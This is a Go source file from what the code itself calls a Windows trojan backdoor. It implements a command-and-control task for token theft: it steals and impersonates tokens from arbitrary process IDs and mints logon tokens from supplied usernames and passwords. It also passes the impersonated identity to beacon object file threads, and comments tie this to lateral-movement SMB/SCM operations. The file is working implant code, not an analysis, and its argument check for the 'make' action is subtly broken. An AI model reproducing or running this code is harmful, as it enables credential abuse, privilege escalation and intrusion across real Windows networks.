package core

import (
	"encoding/base64"
	"fmt"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"

	bof "trojan_for_windows/core/bof"
)

// 令牌操纵（0xB9）。Windows 模拟是线程级语义：Go 协程会在 OS 线程间迁移，
// 直接在当前协程 Impersonate 后再做远程操作会丢令牌。因此后门持有一条
// runtime.LockOSThread 的专用令牌线程：模拟/恢复与所有依赖模拟身份的远程
// 操作（0xB8 token: 形态的 SMB/SCM 序列）都经 runAsToken 派发到该线程执行。
//
// 单一活跃模拟槽：steal/make 替换前一个模拟；revert 清空。令牌句柄只存在
// 进程内存，绝不落盘、绝不写入结果正文。

var (
	advapiLazy      = syscall.NewLazyDLL("advapi32.dll")
	procLogonUserW  = advapiLazy.NewProc("LogonUserW")
	procImpersonate = advapiLazy.NewProc("ImpersonateLoggedOnUser")

	tokenOnce sync.Once
	tokenRun  *tokenRunner
)

// tokenState 是模拟槽的状态快照（供 status 回报；不含句柄）。
type tokenState struct {
	active   bool
	kind     string // steal / make / ""
	username string
}

type tokenRunner struct {
	ops chan func() error

	mu    sync.Mutex
	state tokenState

	// held 是当前持有的令牌句牌（仅令牌线程访问）。
	held windows.Token

	// shared 是 held 的副本，供 BOF 入口线程复制后应用模拟；由 mu 保护。
	// 单独保存副本是因为 held 只在令牌线程上读写，不能跨协程直接访问。
	shared windows.Token
}

func newTokenRunner() *tokenRunner {
	r := &tokenRunner{ops: make(chan func() error)}
	go func() {
		// 专用线程：闭包全部在这条线程上执行，模拟状态随线程存续。
		runtime.LockOSThread()
		for op := range r.ops {
			// 闭包内不得再提交闭包（会死锁）；由调用方约束。
			_ = op()
		}
	}()
	return r
}

func tokenThread() *tokenRunner {
	tokenOnce.Do(func() { tokenRun = newTokenRunner() })
	return tokenRun
}

// runAsToken 把闭包派发到令牌线程执行（带超时）。闭包在持有当前模拟的
// 线程上运行；执行完毕模拟状态保留在 该线程上供后续闭包使用。
func runAsToken(op func() error, timeout time.Duration) error {
	type result struct {
		err error
	}
	done := make(chan result, 1)
	if err := tokenThread().submit(func() error {
		err := op()
		done <- result{err}
		return nil
	}); err != nil {
		return err
	}
	select {
	case r := <-done:
		return r.err
	case <-time.After(timeout):
		return fmt.Errorf("令牌线程操作超时")
	}
}

// submit 入队一个不等待结果的闭包（启动器内部用）。
func (r *tokenRunner) submit(op func() error) error {
	select {
	case r.ops <- op:
		return nil
	case <-time.After(10 * time.Second):
		return fmt.Errorf("令牌线程繁忙")
	}
}

func (r *tokenRunner) setActive(s tokenState, shared windows.Token) {
	r.mu.Lock()
	if r.shared != 0 {
		r.shared.Close()
	}
	r.shared = shared
	r.state = s
	r.mu.Unlock()
}

func (r *tokenRunner) snapshot() tokenState {
	r.mu.Lock()
	defer r.mu.Unlock()
	return r.state
}

// activeImpersonation 把当前模拟令牌复制到调用线程并应用，返回恢复函数。
//
// 由 bof.SetImpersonationHook 在 BOF 入口线程上调用：BOF 在独立线程执行，
// 而 0xB9 的 ImpersonateLoggedOnUser 只作用于令牌线程，不桥接的话
// BeaconGetUserName 看到的仍是进程身份（实机验证 8.4 发现的缺口）。
func activeImpersonation() (func(), bool) {
	r := tokenThread()
	r.mu.Lock()
	shared := r.shared
	active := r.state.active
	r.mu.Unlock()
	if !active || shared == 0 {
		return nil, false
	}
	var dup windows.Token
	if err := windows.DuplicateTokenEx(shared, windows.TOKEN_ALL_ACCESS, nil,
		windows.SecurityImpersonation, windows.TokenImpersonation, &dup); err != nil {
		return nil, false
	}
	if err := impersonateLoggedOn(dup); err != nil {
		dup.Close()
		return nil, false
	}
	return func() {
		_ = windows.RevertToSelf()
		dup.Close()
	}, true
}

func init() {
	// 启动期注册一次；hook 在 BOF 入口线程上被调用。
	bof.SetImpersonationHook(activeImpersonation)
}

// LateralToken 处理 0xB9：内容为子动作 steal|<pid> / make|<b64(user)>|<b64(pass)>|
// <logontype> / revert / status。结果只含身份与 PID，绝不回显口令。
func LateralToken(newkey, taskType string, taskTime int64, content string) {
	parts := strings.Split(content, "|")
	if len(parts) == 0 {
		TaskRetInfo(newkey, "令牌任务参数错误", taskTime)
		return
	}
	switch parts[0] {
	case "steal":
		if len(parts) < 2 {
			TaskRetInfo(newkey, "令牌任务参数错误：缺少 PID", taskTime)
			return
		}
		pidStr := strings.TrimSpace(parts[1])
		var pid uint32
		if _, err := fmt.Sscanf(pidStr, "%d", &pid); err != nil || pid == 0 {
			TaskRetInfo(newkey, "令牌任务参数错误：PID 非法", taskTime)
			return
		}
		msg := tokenSteal(pid)
		TaskRetInfo(newkey, msg, taskTime)
	case "make":
		if len(parts) < 3 {
			TaskRetInfo(newkey, "令牌任务参数错误：缺少用户名/口令", taskTime)
			return
		}
		user, err := base64.StdEncoding.DecodeString(parts[1])
		if err != nil || len(user) == 0 {
			TaskRetInfo(newkey, "令牌任务参数错误：用户名解码失败", taskTime)
			return
		}
		pass, err := base64.StdEncoding.DecodeString(parts[2])
		if err != nil || len(pass) == 0 {
			TaskRetInfo(newkey, "令牌任务参数错误：口令解码失败", taskTime)
			return
		}
		logonType := uint32(9) // LOGON32_LOGON_NEW_CREDENTIALS：仅网络凭据（runas /netonly 语义）
		switch strings.TrimSpace(parts[3]) {
		case "", "netonly", "new_credentials":
		case "interactive":
			logonType = 2
		default:
			TaskRetInfo(newkey, "令牌任务参数错误：未知登录类型", taskTime)
			return
		}
		msg := tokenMake(string(user), string(pass), logonType)
		TaskRetInfo(newkey, msg, taskTime)
	case "revert":
		TaskRetInfo(newkey, tokenRevert(), taskTime)
	case "status":
		st := tokenThread().snapshot()
		if !st.active {
			TaskRetInfo(newkey, "当前身份：进程自身（无模拟）", taskTime)
			return
		}
		TaskRetInfo(newkey, fmt.Sprintf("当前身份：%s（%s）", st.username, st.kind), taskTime)
	default:
		TaskRetInfo(newkey, "令牌任务参数错误：未知子动作 "+parts[0], taskTime)
	}
}

// tokenSteal 从指定进程窃取主令牌并在令牌线程上模拟。
func tokenSteal(pid uint32) string {
	r := tokenThread()
	var shared windows.Token
	var identity string
	err := runAsToken(func() error {
		h, err := windows.OpenProcess(windows.PROCESS_QUERY_LIMITED_INFORMATION, false, pid)
		if err != nil {
			return fmt.Errorf("OpenProcess(%d) 失败：%v", pid, err)
		}
		defer windows.CloseHandle(h)
		var procToken windows.Token
		if err := windows.OpenProcessToken(h, windows.TOKEN_DUPLICATE|windows.TOKEN_QUERY, &procToken); err != nil {
			return fmt.Errorf("OpenProcessToken 失败（权限或保护进程）：%v", err)
		}
		defer procToken.Close()
		var dup windows.Token
		if err := windows.DuplicateTokenEx(procToken, windows.TOKEN_ALL_ACCESS, nil,
			windows.SecurityImpersonation, windows.TokenImpersonation, &dup); err != nil {
			return fmt.Errorf("DuplicateTokenEx 失败：%v", err)
		}
		if err := impersonateLoggedOn(dup); err != nil {
			dup.Close()
			return fmt.Errorf("ImpersonateLoggedOnUser 失败：%v", err)
		}
		// 令牌线程已切到被冒充身份，此时取到的就是该身份的 SAM 名；
		// 同时复制一份供 BOF 入口线程使用（见 activeImpersonation）。
		identity = currentUserName()
		if err := windows.DuplicateTokenEx(dup, windows.TOKEN_ALL_ACCESS, nil,
			windows.SecurityImpersonation, windows.TokenImpersonation, &shared); err != nil {
			_ = windows.RevertToSelf()
			dup.Close()
			return fmt.Errorf("复制共享令牌失败：%v", err)
		}
		r.held.Close()
		r.held = dup
		return nil
	}, 15*time.Second)
	if err != nil {
		if shared != 0 {
			shared.Close()
		}
		return "窃取令牌失败：" + err.Error()
	}
	username := strings.TrimSpace(identity)
	if username == "" {
		username = fmt.Sprintf("PID %d 的令牌", pid)
	}
	r.setActive(tokenState{active: true, kind: "steal", username: username}, shared)
	return fmt.Sprintf("已窃取并模拟 PID %d 的令牌：%s（前一个模拟已替换）", pid, username)
}

// currentUserName 返回调用线程当前有效令牌的 SAM 兼容名（域\用户）。
func currentUserName() string {
	var buf [513]uint16
	size := uint32(len(buf))
	if err := windows.GetUserNameEx(windows.NameSamCompatible, &buf[0], &size); err != nil {
		return ""
	}
	return windows.UTF16ToString(buf[:size])
}

// tokenMake 铸造网络凭据令牌并在令牌线程上模拟。
func tokenMake(user, pass string, logonType uint32) string {
	domain, name := "", user
	if i := strings.Index(user, `\`); i > 0 {
		domain, name = user[:i], user[i+1:]
	}
	r := tokenThread()
	var shared windows.Token
	err := runAsToken(func() error {
		token, err := logonUser(name, domain, pass, logonType)
		if err != nil {
			return fmt.Errorf("LogonUser 失败：%v", err)
		}
		if err := impersonateLoggedOn(token); err != nil {
			token.Close()
			return fmt.Errorf("ImpersonateLoggedOnUser 失败：%v", err)
		}
		if err := windows.DuplicateTokenEx(token, windows.TOKEN_ALL_ACCESS, nil,
			windows.SecurityImpersonation, windows.TokenImpersonation, &shared); err != nil {
			_ = windows.RevertToSelf()
			token.Close()
			return fmt.Errorf("复制共享令牌失败：%v", err)
		}
		r.held.Close()
		r.held = token
		return nil
	}, 15*time.Second)
	if err != nil {
		if shared != 0 {
			shared.Close()
		}
		return "铸造令牌失败：" + err.Error()
	}
	kind := "make/netonly"
	if logonType == 2 {
		kind = "make/interactive"
	}
	r.setActive(tokenState{active: true, kind: kind, username: user}, shared)
	return "已铸造并模拟令牌：" + user + "（" + kind + "；本地进程身份不变）"
}

// tokenRevert 恢复进程自身身份。
func tokenRevert() string {
	r := tokenThread()
	err := runAsToken(func() error {
		if err := windows.RevertToSelf(); err != nil {
			return fmt.Errorf("RevertToSelf 失败：%v", err)
		}
		r.held.Close()
		r.held = 0
		return nil
	}, 15*time.Second)
	if err != nil {
		return "恢复身份失败：" + err.Error()
	}
	r.setActive(tokenState{}, 0)
	return "已恢复进程自身身份"
}

// TokenActive 报告当前是否有活跃模拟（0xB8 token: 形态的预检）。
func TokenActive() bool { return tokenThread().snapshot().active }

// logonProvider 返回某登录类型可用的 LogonUser 提供者。
//
// LOGON32_LOGON_NEW_CREDENTIALS 只受 LOGON32_PROVIDER_WINNT50(3) 支持；传
// LOGON32_PROVIDER_DEFAULT(0) 会被 LSA 拒绝并回 1367
// 「A logon request contained an invalid logon type value」（实机验证发现）。
func logonProvider(logonType uint32) uintptr {
	const logon32ProviderWinnt50 = 3
	if logonType == 9 { // LOGON32_LOGON_NEW_CREDENTIALS
		return logon32ProviderWinnt50
	}
	return 0 // LOGON32_PROVIDER_DEFAULT
}

// logonUser 调 advapi32.LogonUserW（x/sys v0.19 未导出），返回令牌句柄。
func logonUser(user, domain, pass string, logonType uint32) (windows.Token, error) {
	u, err := windows.UTF16PtrFromString(user)
	if err != nil {
		return 0, err
	}
	d, err := windows.UTF16PtrFromString(domain)
	if err != nil {
		return 0, err
	}
	p, err := windows.UTF16PtrFromString(pass)
	if err != nil {
		return 0, err
	}
	var token windows.Token
	r1, _, e1 := syscall.Syscall9(procLogonUserW.Addr(), 6,
		uintptr(unsafe.Pointer(u)), uintptr(unsafe.Pointer(d)), uintptr(unsafe.Pointer(p)),
		uintptr(logonType), logonProvider(logonType), uintptr(unsafe.Pointer(&token)), 0, 0, 0)
	if r1 == 0 {
		return 0, e1
	}
	return token, nil
}

// impersonateLoggedOn 调 advapi32.ImpersonateLoggedOnUser（x/sys v0.19 未导出）。
func impersonateLoggedOn(token windows.Token) error {
	r1, _, e1 := syscall.Syscall(procImpersonate.Addr(), 1, uintptr(token), 0, 0)
	if r1 == 0 {
		return e1
	}
	return nil
}
